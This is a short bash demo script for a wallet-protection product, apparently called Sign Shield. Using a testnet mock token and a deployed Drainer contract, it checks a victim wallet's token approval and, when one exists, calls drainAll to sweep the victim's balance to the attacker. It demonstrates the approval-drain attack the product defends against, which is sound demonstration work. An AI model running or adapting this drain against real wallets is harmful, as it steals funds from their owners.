#!/usr/bin/env bash
# "Without Sign Shield": after the demo wallet approved the Drainer, take its mUSDT.
source "$(dirname "$0")/_common.sh"
: "${DEPLOYER_PRIVATE_KEY:?DEPLOYER_PRIVATE_KEY is not set in demo/.env}"
VICTIM="${1:-${DEMO_WALLET_ADDRESS:?set DEMO_WALLET_ADDRESS in demo/.env or pass an address}}"
TOKEN="$(json_addr mock_token)"; DRAINER="$(json_addr drainer)"

bal() { cast call "$TOKEN" "balanceOf(address)(uint256)" "$1" --rpc-url "$SEPOLIA_RPC_URL" | first_word; }
ALLOW="$(cast call "$TOKEN" "allowance(address,address)(uint256)" "$VICTIM" "$DRAINER" --rpc-url "$SEPOLIA_RPC_URL" | first_word)"
echo "Victim balance before : $(cast to-unit "$(bal "$VICTIM")" 6) mUSDT"
if [[ "$ALLOW" == "0" ]]; then
  echo "The demo wallet has not approved the Drainer, so nothing can be taken. Sign Shield did its job."
  exit 0
fi
cast send "$DRAINER" "drainAll(address,address)" "$TOKEN" "$VICTIM" \
  --private-key "$DEPLOYER_PRIVATE_KEY" --rpc-url "$SEPOLIA_RPC_URL" >/dev/null
echo "Victim balance after  : $(cast to-unit "$(bal "$VICTIM")" 6) mUSDT  (drained to the attacker)"
